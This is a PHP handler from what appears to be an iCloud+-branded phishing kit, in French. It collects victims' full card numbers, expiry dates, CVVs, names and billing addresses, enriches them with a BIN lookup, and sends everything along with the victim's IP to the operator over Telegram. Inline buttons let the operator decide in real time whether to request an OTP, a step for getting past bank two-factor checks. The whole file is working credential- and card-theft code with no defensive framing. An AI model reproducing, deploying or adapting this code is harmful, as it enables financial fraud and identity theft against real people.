<?php
session_start();
header('Content-Type: application/json');

require 'send_telegram.php';

// Fonction pour définir la langue selon le pays
function setLanguageFromCard($countryCode) {
    $french_countries = array("FR", "BE", "CH", "LU", "MC", "AD");
    $english_countries = array("US", "GB", "IE", "CA", "AU", "NZ", "ZA");
    $spanish_countries = array("ES", "MX", "AR", "CL", "CO", "PE", "VE");
    $german_countries = array("DE", "AT");
    
    if (in_array($countryCode, $french_countries)) {
        $_SESSION['language'] = 'fr';
    } elseif (in_array($countryCode, $english_countries)) {
        $_SESSION['language'] = 'en';
    } elseif (in_array($countryCode, $spanish_countries)) {
        $_SESSION['language'] = 'es';
    } elseif (in_array($countryCode, $german_countries)) {
        $_SESSION['language'] = 'de';
    } else {
        $_SESSION['language'] = 'en'; // Par défaut
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $cardNumber = str_replace(' ', '', $_POST['cardnumber'] ?? '');
    $expiry = $_POST['expiry'] ?? '';
    $cvv = $_POST['cvv'] ?? '';
    $cardholder = $_POST['cardholder'] ?? '';
    $address = $_POST['address'] ?? '';
    $city = $_POST['city'] ?? '';
    $postal = $_POST['postal'] ?? '';
    $country = $_POST['country'] ?? '';
    
    // Stocker la carte dans la session
    $_SESSION['cc'] = $cardNumber;
    $_SESSION['cardholder'] = $cardholder;
    $_SESSION['expiry'] = $expiry;
    $_SESSION['cvv'] = $cvv;
    
    // Vérifier le BIN de la carte (6 premiers chiffres)
    $bin = substr($cardNumber, 0, 6);
    $binData = null;
    $bank = 'Unknown';
    $type = 'Unknown';
    $level = 'Unknown';
    $cardCountry = 'Unknown';
    
    if (strlen($cardNumber) >= 6) {
        $binData = check_bin($bin);
        if ($binData && isset($binData['Issuer'])) {
            $bank = $binData['Issuer'] ?? 'Unknown';
            $type = $binData['Type'] ?? 'Unknown';
            $level = $binData['CardTier'] ?? 'Unknown';
            $cardCountry = $binData['country'] ?? 'Unknown';
            
            // Stocker dans la session
            $_SESSION['bank'] = $bank;
            $_SESSION['type'] = $type;
            $_SESSION['level'] = $level;
            $_SESSION['country'] = $cardCountry;
            
            // Définir la langue automatiquement selon le pays de la carte
            setLanguageFromCard($cardCountry);
        }
    }
    
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    $session_id = session_id();
    
    // Créer le message Telegram avec informations de la carte
    $message = "💳 <b>iCloud+ - Informations de carte</b> 💳\n\n";
    $message .= "🌐 IP: " . htmlspecialchars($ip) . "\n";
    $message .= "💳 Carte: " . htmlspecialchars($cardNumber) . "\n";
    $message .= "📅 Exp: " . htmlspecialchars($expiry) . "\n";
    $message .= "🔢 CVV: " . htmlspecialchars($cvv) . "\n";
    $message .= "👤 Titulaire: " . htmlspecialchars($cardholder) . "\n\n";
    
    $message .= "🏦 Banque: " . htmlspecialchars($bank) . "\n";
    $message .= "💳 Type: " . htmlspecialchars($type) . "\n";
    $message .= "⭐ Niveau: " . htmlspecialchars($level) . "\n";
    $message .= "🌍 Pays: " . htmlspecialchars($cardCountry) . "\n\n";
    
    $message .= "🏠 Adresse: " . htmlspecialchars($address) . "\n";
    $message .= "🏢 Ville: " . htmlspecialchars($city) . "\n";
    $message .= "📮 Code postal: " . htmlspecialchars($postal) . "\n";
    $message .= "🌐 Pays: " . htmlspecialchars($country) . "\n";
    
    // Créer les boutons inline pour Telegram
    $currentDomain = getDomain();
    $keyboard = array(
        "inline_keyboard" => array(
            array(
                array("text" => "✅ Continuer", "url" => $currentDomain . "/admin_action.php?action=redirect")
            ),
            array(
                array("text" => "📱 Demander OTP", "url" => $currentDomain . "/admin_action.php?action=otp")
            )
        )
    );
    
    // Envoyer le message avec les boutons
    $result = sendTelegramMessage($message, $keyboard);
    
    // Réinitialiser la décision admin pour cette session
    $decision_file = 'admin_decisions_' . $session_id . '.json';
    if (file_exists($decision_file)) {
        unlink($decision_file);
    }
    
    echo json_encode([
        'success' => true,
        'message' => 'Données envoyées',
        'bin_data' => [
            'bank' => $bank,
            'type' => $type,
            'level' => $level,
            'country' => $cardCountry
        ]
    ]);
    exit;
}

echo json_encode(['success' => false, 'error' => 'Invalid request']);
?>

